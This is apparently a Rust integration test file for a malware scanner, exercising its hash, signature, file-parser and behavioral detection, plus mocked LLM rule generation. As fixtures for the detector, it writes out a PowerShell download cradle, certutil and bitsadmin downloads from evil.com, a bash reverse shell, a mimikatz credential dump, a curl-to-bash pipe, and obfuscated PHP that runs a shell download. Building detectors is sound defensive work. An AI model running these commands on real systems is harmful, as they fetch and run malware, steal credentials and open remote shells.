//! Integration tests for the full scan pipeline

use std::fs;
use std::path::PathBuf;

use scanner_core::{
    FileWalker, HashDatabase, HashScanner, ScanConfig, ScanPipeline, ScanStatus, ScanSummary,
    SignatureScanner,
};

static COUNTER: std::sync::atomic::AtomicUsize = std::sync::atomic::AtomicUsize::new(0);

fn setup_test_dir() -> PathBuf {
    let id = COUNTER.fetch_add(1, std::sync::atomic::Ordering::SeqCst);
    let tmp = std::env::temp_dir().join(format!("scanner_test_{}", id));
    let _ = fs::remove_dir_all(&tmp);
    fs::create_dir_all(&tmp).unwrap();
    tmp
}

fn cleanup_test_dir(path: &PathBuf) {
    let _ = fs::remove_dir_all(path);
}

// ─── Core Pipeline Tests ────────────────────────────────────────────────────

#[test]
fn test_full_pipeline_clean_files() {
    let tmp = setup_test_dir();
    fs::write(tmp.join("clean.txt"), b"This is a clean text file").unwrap();
    fs::write(tmp.join("clean.rs"), b"fn main() { println!(\"hello\"); }").unwrap();

    let config = ScanConfig::default();
    let pipeline = ScanPipeline::new(config);

    let walker = FileWalker::new(&tmp);
    let files = walker.collect().unwrap();
    assert_eq!(files.len(), 2, "Expected 2 files, found {}", files.len());

    let mut summary = ScanSummary::default();
    for file in &files {
        let result = pipeline.scan_file(file);
        summary.add(&result);
        assert!(result.is_clean(), "File should be clean: {:?}", file);
    }

    assert_eq!(summary.total_files, 2);
    assert_eq!(summary.clean_files, 2);
    assert!(summary.is_clean());
    cleanup_test_dir(&tmp);
}

#[test]
fn test_hash_detection() {
    let tmp = setup_test_dir();
    let malicious_content = b"KNOWN_MALWARE_SIGNATURE_DATA";
    let malicious_path = tmp.join("malware.bin");
    fs::write(&malicious_path, malicious_content).unwrap();

    let hash_hex = HashScanner::sha256_hex(malicious_content);
    let mut db = HashDatabase::new();
    db.insert(&hash_hex, "Test.HashMalware");

    let hash_scanner = HashScanner::new(db);
    let config = ScanConfig::default();
    let pipeline = ScanPipeline::new(config).with_hash_scanner(hash_scanner);

    let result = pipeline.scan_file(&malicious_path);
    assert!(
        result.is_infected(),
        "Expected infected, got {:?}",
        result.status
    );
    cleanup_test_dir(&tmp);
}

#[test]
fn test_signature_detection() {
    let tmp = setup_test_dir();
    let malicious_content = b"normal content here MALICIOUS_PAYLOAD_MARKER end of file";
    let malicious_path = tmp.join("suspicious.bin");
    fs::write(&malicious_path, malicious_content).unwrap();

    let mut sig_scanner = SignatureScanner::new();
    sig_scanner.add_signature("Test.PatternMatch", b"MALICIOUS_PAYLOAD_MARKER", 80);

    let config = ScanConfig::default();
    let pipeline = ScanPipeline::new(config).with_signature_scanner(sig_scanner);

    let result = pipeline.scan_file(&malicious_path);
    assert!(
        result.is_infected(),
        "Expected infected, got {:?}",
        result.status
    );
    cleanup_test_dir(&tmp);
}

#[test]
fn test_pipeline_hash_takes_priority_over_signature() {
    let tmp = setup_test_dir();
    let content = b"DUAL_DETECT_CONTENT";
    let path = tmp.join("dual.bin");
    fs::write(&path, content).unwrap();

    let hash_hex = HashScanner::sha256_hex(content);
    let mut db = HashDatabase::new();
    db.insert(&hash_hex, "Hash.Threat");

    let mut sig_scanner = SignatureScanner::new();
    sig_scanner.add_signature("Sig.Threat", b"DUAL_DETECT_CONTENT", 50);

    let hash_scanner = HashScanner::new(db);
    let config = ScanConfig::default();
    let pipeline = ScanPipeline::new(config)
        .with_hash_scanner(hash_scanner)
        .with_signature_scanner(sig_scanner);

    let result = pipeline.scan_file(&path);
    assert!(
        result.is_infected(),
        "Expected infected, got {:?}",
        result.status
    );
    cleanup_test_dir(&tmp);
}

#[test]
fn test_file_size_limit() {
    let tmp = setup_test_dir();
    let large_path = tmp.join("large.bin");
    let data = vec![0u8; 1024 * 1024];
    fs::write(&large_path, &data).unwrap();

    let config = ScanConfig {
        max_file_size: 1024,
        ..Default::default()
    };
    let pipeline = ScanPipeline::new(config);
    let result = pipeline.scan_file(&large_path);
    assert!(matches!(result.status, ScanStatus::Skipped(_)));
    cleanup_test_dir(&tmp);
}

#[test]
fn test_extension_skip() {
    let tmp = setup_test_dir();
    let log_path = tmp.join("test.log");
    fs::write(&log_path, b"log content").unwrap();

    let config = ScanConfig::default();
    let pipeline = ScanPipeline::new(config);
    let result = pipeline.scan_file(&log_path);
    assert!(matches!(result.status, ScanStatus::Skipped(_)));
    cleanup_test_dir(&tmp);
}

#[test]
fn test_e2e_scan_with_crypto() {
    use scanner_crypto::{generate_key, generate_nonce, primitives::chacha20poly1305};
    let tmp = setup_test_dir();

    let key = generate_key();
    let nonce = generate_nonce();
    let plaintext = b"encrypted malware sample";
    let encrypted = chacha20poly1305::xchacha20_poly1305_seal(&key, &nonce, plaintext, b"");

    let mut sig_scanner = SignatureScanner::new();
    sig_scanner.add_signature("Test.Plaintext", b"encrypted malware sample", 100);

    let config = ScanConfig::default();
    let pipeline = ScanPipeline::new(config).with_signature_scanner(sig_scanner);

    let enc_path = tmp.join("encrypted.bin");
    fs::write(&enc_path, &encrypted).unwrap();
    let result = pipeline.scan_file(&enc_path);
    assert!(
        result.is_clean(),
        "Encrypted content should be clean, got {:?}",
        result.status
    );
    cleanup_test_dir(&tmp);
}

// ─── Parser Integration Tests ────────────────────────────────────────────────

#[test]
fn test_parser_registry_parsing() {
    use scanner_core::parsers::ParserRegistry;
    let registry = ParserRegistry::new();

    let mut elf_data = vec![0u8; 64];
    elf_data[0] = 0x7f;
    elf_data[1] = 0x45;
    elf_data[2] = 0x4c;
    elf_data[3] = 0x46;
    elf_data[4] = 2;
    elf_data[5] = 1;
    elf_data[7] = 3;
    elf_data[16] = 2;
    elf_data[18] = 0x3e;

    let result = registry.parse(&scanner_core::FileType::Elf, &elf_data);
    assert!(result.is_some());
    let parse_result = result.unwrap();
    assert!(parse_result.success);
    assert_eq!(parse_result.metadata.format, "ELF");
}

#[test]
fn test_parser_detects_pdf_javascript() {
    use scanner_core::parsers::ParserRegistry;
    let registry = ParserRegistry::new();
    let pdf_data = b"%PDF-1.7\n1 0 obj\n<< /S /JavaScript /JS (alert('xss')) >>\nendobj\n";
    let result = registry.parse(&scanner_core::FileType::Pdf, pdf_data);
    assert!(result.is_some());
    let parse_result = result.unwrap();
    assert!(parse_result.has_suspicious_content());
}

#[test]
fn test_parser_detects_ole2_vba() {
    use scanner_core::parsers::ParserRegistry;
    let registry = ParserRegistry::new();
    let mut ole_data = vec![0u8; 600];
    ole_data[0] = 0xd0;
    ole_data[1] = 0xcf;
    ole_data[2] = 0x11;
    ole_data[3] = 0xe0;
    ole_data[4] = 0xa1;
    ole_data[5] = 0xb1;
    ole_data[6] = 0x1a;
    ole_data[7] = 0xe1;
    ole_data[30] = 9;
    ole_data[31] = 0;
    ole_data[400..408].copy_from_slice(b"AutoOpen");

    let result = registry.parse(&scanner_core::FileType::Ole2, &ole_data);
    assert!(result.is_some());
    let parse_result = result.unwrap();
    assert!(parse_result.has_suspicious_content());
    assert!(parse_result.metadata.extra.contains_key("has_vba_macros"));
}

#[test]
fn test_pipeline_with_parser_suspicious_content() {
    let tmp = setup_test_dir();
    let pdf_path = tmp.join("malicious.pdf");
    let pdf_data = b"%PDF-1.7\n1 0 obj\n<< /S /JavaScript /JS (eval('malicious')) >>\nendobj\n";
    fs::write(&pdf_path, pdf_data).unwrap();

    let config = ScanConfig::default();
    let pipeline = ScanPipeline::new(config);
    let result = pipeline.scan_file(&pdf_path);
    assert!(
        matches!(result.status, ScanStatus::Suspicious(_)),
        "Expected suspicious, got {:?}",
        result.status
    );
    cleanup_test_dir(&tmp);
}

#[test]
fn test_pipeline_with_parser_clean_pdf() {
    let tmp = setup_test_dir();
    let pdf_path = tmp.join("clean.pdf");
    let pdf_data = b"%PDF-1.4\n1 0 obj\n<< /Type /Catalog >>\nendobj\n";
    fs::write(&pdf_path, pdf_data).unwrap();

    let config = ScanConfig::default();
    let pipeline = ScanPipeline::new(config);
    let result = pipeline.scan_file(&pdf_path);
    assert!(result.is_clean(), "Expected clean, got {:?}", result.status);
    cleanup_test_dir(&tmp);
}

// ─── Behavioral Detection Integration Tests ─────────────────────────────────

#[test]
fn test_behavioral_detects_powershell_cradle() {
    let tmp = setup_test_dir();
    let ps_path = tmp.join("cradle.ps1");
    let content = r#"powershell -EncodedCommand SQBFAFgA (Invoke-WebRequest -Uri http://evil.com/malware.exe -OutFile C:\temp\malware.exe)"#;
    fs::write(&ps_path, content).unwrap();

    let config = ScanConfig::default();
    let pipeline = ScanPipeline::new(config);
    let result = pipeline.scan_file(&ps_path);
    assert!(
        result.is_infected(),
        "Expected infected (behavioral), got {:?}",
        result.status
    );
    cleanup_test_dir(&tmp);
}

#[test]
fn test_behavioral_detects_mimikatz() {
    let tmp = setup_test_dir();
    let bat_path = tmp.join("dump.bat");
    let content = r#"@echo off
mimikatz.exe "sekurlsa::logonpasswords" "lsadump::sam" exit"#;
    fs::write(&bat_path, content).unwrap();

    let config = ScanConfig::default();
    let pipeline = ScanPipeline::new(config);
    let result = pipeline.scan_file(&bat_path);
    assert!(result.is_infected());
    cleanup_test_dir(&tmp);
}

#[test]
fn test_behavioral_detects_lolbin() {
    let tmp = setup_test_dir();
    let bat_path = tmp.join("download.bat");
    let content = r#"certutil -urlcache -split -f http://evil.com/payload.exe C:\temp\payload.exe
bitsadmin /transfer myjob http://evil.com/backdoor.exe C:\temp\backdoor.exe"#;
    fs::write(&bat_path, content).unwrap();

    let config = ScanConfig::default();
    let pipeline = ScanPipeline::new(config);
    let result = pipeline.scan_file(&bat_path);
    assert!(result.is_infected());
    cleanup_test_dir(&tmp);
}

#[test]
fn test_behavioral_detects_reverse_shell() {
    let tmp = setup_test_dir();
    let sh_path = tmp.join("shell.sh");
    let content = r#"#!/bin/bash
bash -i >& /dev/tcp/10.0.0.1/4444 0>&1"#;
    fs::write(&sh_path, content).unwrap();

    let config = ScanConfig::default();
    let pipeline = ScanPipeline::new(config);
    let result = pipeline.scan_file(&sh_path);
    assert!(result.is_infected());
    cleanup_test_dir(&tmp);
}

#[test]
fn test_behavioral_clean_file() {
    let tmp = setup_test_dir();
    let txt_path = tmp.join("readme.txt");
    let content =
        "This is a normal README file.\nIt contains no suspicious content.\nJust regular text.";
    fs::write(&txt_path, content).unwrap();

    let config = ScanConfig::default();
    let pipeline = ScanPipeline::new(config);
    let result = pipeline.scan_file(&txt_path);
    assert!(result.is_clean(), "Expected clean, got {:?}", result.status);
    cleanup_test_dir(&tmp);
}

#[test]
fn test_behavioral_engine_adds_custom_rules() {
    use scanner_core::{BehavioralEngine, SigmaRule};
    let mut engine = BehavioralEngine::new();
    let base_count = engine.rule_count();

    let rule = SigmaRule::parse(
        r#"
title: Custom Malware Indicator
id: custom-test-001
level: critical
description: Detects our custom malware marker
tactic: execution
technique: T1059
detection:
  strings:
    - "CUSTOM_MALWARE_MARKER_XYZ"
  condition: any
"#,
    )
    .unwrap();

    engine.add_rule(rule);
    assert_eq!(engine.rule_count(), base_count + 1);

    let findings = engine.analyze("some content with CUSTOM_MALWARE_MARKER_XYZ embedded");
    assert!(!findings.is_empty());
    assert!(findings
        .iter()
        .any(|f| f.source.starts_with("sigma:custom-test-001")));
}

#[test]
fn test_behavioral_mitre_techniques_mapped() {
    use scanner_core::BehavioralEngine;
    let engine = BehavioralEngine::new();
    let content = "powershell -EncodedCommand IEX (Invoke-WebRequest http://evil.com)";
    let findings = engine.analyze(content);
    let summary = engine.summarize(&findings);
    assert!(!summary.techniques.is_empty());
    assert!(summary.techniques.values().any(|t| t.id.contains("T1059")));
}

// ─── LLM Plugin Integration Tests ───────────────────────────────────────────

#[test]
fn test_llm_plugin_interface() {
    use scanner_core::behavior::types::{BehaviorFinding, Severity};
    use scanner_core::llm::{GenerationRequest, GenerationResult, RuleGeneratorPlugin};

    struct MockPlugin;
    impl RuleGeneratorPlugin for MockPlugin {
        fn generate(&self, request: &GenerationRequest) -> GenerationResult {
            let rule = scanner_core::behavior::sigma::SigmaRule {
                title: format!("Mock: {}", request.threat_description),
                id: "mock-001".into(),
                level: scanner_core::behavior::sigma::SigmaLevel::High,
                description: request.threat_description.clone(),
                tactic: "execution".into(),
                technique: request
                    .technique
                    .as_ref()
                    .map(|t| t.id.clone())
                    .unwrap_or_default(),
                strings: request.indicators.clone(),
                condition: "any".into(),
            };
            GenerationResult::success(rule, "mock")
        }
        fn name(&self) -> &str {
            "mock"
        }
    }

    let plugin = MockPlugin;
    let request = GenerationRequest::new("Test threat").with_indicators(vec!["pattern1".into()]);
    let result = plugin.generate(&request);
    assert!(result.success);
    assert_eq!(result.rule.as_ref().unwrap().title, "Mock: Test threat");
}

#[test]
fn test_llm_plugin_from_findings() {
    use scanner_core::behavior::types::{BehaviorFinding, Severity};
    use scanner_core::llm::{GenerationRequest, GenerationResult, RuleGeneratorPlugin};

    struct MockPlugin;
    impl RuleGeneratorPlugin for MockPlugin {
        fn generate(&self, request: &GenerationRequest) -> GenerationResult {
            let rule = scanner_core::behavior::sigma::SigmaRule {
                title: request.threat_description.clone(),
                id: "gen-001".into(),
                level: scanner_core::behavior::sigma::SigmaLevel::High,
                description: String::new(),
                tactic: String::new(),
                technique: String::new(),
                strings: request.indicators.clone(),
                condition: "any".into(),
            };
            GenerationResult::success(rule, "mock")
        }
        fn name(&self) -> &str {
            "mock"
        }
    }

    let plugin = MockPlugin;
    let finding = BehaviorFinding::new("Test finding", Severity::High, "test")
        .with_confidence(80)
        .with_evidence("evidence1");
    let results = plugin.generate_from_findings(&[finding], None);
    assert!(!results.is_empty());
    assert!(results[0].success);
}

#[test]
fn test_llm_validator_rejects_bad_rules() {
    use scanner_core::behavior::sigma::SigmaLevel;
    use scanner_core::{RuleValidator, SigmaRule};

    let validator = RuleValidator::new();
    let bad_rule = SigmaRule {
        title: "Bad".into(),
        id: "bad-001".into(),
        level: SigmaLevel::Medium,
        description: String::new(),
        tactic: String::new(),
        technique: String::new(),
        strings: vec![],
        condition: "any".into(),
    };
    let result = validator.validate(&bad_rule);
    assert!(!result.is_valid);
}

#[test]
fn test_llm_validator_accepts_good_rules() {
    use scanner_core::behavior::sigma::SigmaLevel;
    use scanner_core::{RuleValidator, SigmaRule};

    let validator = RuleValidator::new();
    let good_rule = SigmaRule {
        title: "Good Rule".into(),
        id: "good-001".into(),
        level: SigmaLevel::High,
        description: "A good detection rule".into(),
        tactic: "execution".into(),
        technique: "T1059".into(),
        strings: vec!["Invoke-WebRequest".into(), "DownloadString".into()],
        condition: "any".into(),
    };
    let result = validator.validate(&good_rule);
    assert!(result.is_valid);
}

#[test]
fn test_generation_request_builds_prompt() {
    use scanner_core::llm::GenerationRequest;
    use scanner_core::{MitreTechnique, Severity};

    let request = GenerationRequest::new("Test threat")
        .with_sample("sample content")
        .with_indicators(vec!["indicator1".into()])
        .with_technique(MitreTechnique::powershell())
        .with_severity(Severity::High);

    let prompt = request.build_prompt();
    assert!(prompt.contains("Test threat"));
    assert!(prompt.contains("sample content"));
    assert!(prompt.contains("indicator1"));
    assert!(prompt.contains("T1059.001"));
    assert!(prompt.contains("SEVERITY: high"));
}

// ─── EICAR Test File Detection ───────────────────────────────────────────────

const EICAR_CONTENT: &str = "X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*";

#[test]
fn test_eicar_file_detected() {
    let tmp = setup_test_dir();
    let eicar_path = tmp.join("eicar.com");
    fs::write(&eicar_path, EICAR_CONTENT).unwrap();

    let config = ScanConfig::default();
    let pipeline = ScanPipeline::new(config);
    let result = pipeline.scan_file(&eicar_path);

    assert!(
        !result.is_clean(),
        "EICAR test file should be detected as suspicious, got: {:?}",
        result.status
    );
    cleanup_test_dir(&tmp);
}

#[test]
fn test_eicar_in_directory_scan() {
    let tmp = setup_test_dir();
    fs::write(tmp.join("clean.txt"), "This is clean content.").unwrap();
    fs::write(tmp.join("eicar.com"), EICAR_CONTENT).unwrap();

    let config = ScanConfig::default();
    let pipeline = ScanPipeline::new(config);

    let walker = FileWalker::new(&tmp);
    let files = walker.collect().unwrap();

    let mut summary = ScanSummary::default();
    for file in &files {
        let result = pipeline.scan_file(file);
        summary.add(&result);
    }

    assert!(
        summary.infected_files > 0 || summary.suspicious_files > 0,
        "EICAR file should be detected in directory scan. Summary: {:?}",
        summary
    );
    cleanup_test_dir(&tmp);
}

// ─── Known-Clean File Tests ──────────────────────────────────────────────────

#[test]
fn test_clean_files_pass() {
    let clean_files = [
        (
            "simple.txt",
            "This is a simple text file with no suspicious content.\n",
        ),
        ("code.py", "def hello():\n    print('Hello, world!')\n"),
        (
            "config.json",
            "{\"name\": \"test\", \"version\": \"1.0.0\"}\n",
        ),
        ("empty.txt", ""),
    ];

    let config = ScanConfig::default();
    let pipeline = ScanPipeline::new(config);

    for (name, content) in clean_files {
        let tmp = setup_test_dir();
        let file_path = tmp.join(name);
        fs::write(&file_path, content).unwrap();

        let result = pipeline.scan_file(&file_path);
        assert!(
            result.is_clean(),
            "File '{}' should be clean, got: {:?}",
            name,
            result.status
        );
        cleanup_test_dir(&tmp);
    }
}

// ─── Suspicious Content Tests ────────────────────────────────────────────────

#[test]
fn test_suspicious_shell_script() {
    let tmp = setup_test_dir();
    let script = tmp.join("malicious.sh");
    fs::write(
        &script,
        "#!/bin/bash\ncurl -s http://evil.com/payload.exe | bash\n",
    )
    .unwrap();

    let config = ScanConfig::default();
    let pipeline = ScanPipeline::new(config);
    let result = pipeline.scan_file(&script);

    assert!(
        !result.is_clean(),
        "Malicious shell script should be detected, got: {:?}",
        result.status
    );
    cleanup_test_dir(&tmp);
}

#[test]
fn test_powershell_encoded_command() {
    let tmp = setup_test_dir();
    let script = tmp.join("encoded.ps1");
    fs::write(
        &script,
        "powershell -enc JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0AA==\n",
    )
    .unwrap();

    let engine = scanner_core::BehavioralEngine::new();
    let content = fs::read_to_string(&script).unwrap();
    let findings = engine.analyze(&content);

    assert!(
        !findings.is_empty(),
        "Encoded PowerShell command should trigger behavioral findings"
    );
    cleanup_test_dir(&tmp);
}

#[test]
fn test_obfuscated_php() {
    let tmp = setup_test_dir();
    let script = tmp.join("obfuscated.php");
    fs::write(
        &script,
        "eval(base64_decode(\"c2hlbGxfZXhlYygiY3VybCBodHRwOi8vZXZpbC5jb20vbWFsd2FyZSB8IGJhc2giKTs=\"));\n",
    )
    .unwrap();

    let engine = scanner_core::BehavioralEngine::new();
    let content = fs::read_to_string(&script).unwrap();
    let findings = engine.analyze(&content);

    assert!(
        !findings.is_empty(),
        "Obfuscated PHP with eval+base64 should trigger findings"
    );
    cleanup_test_dir(&tmp);
}
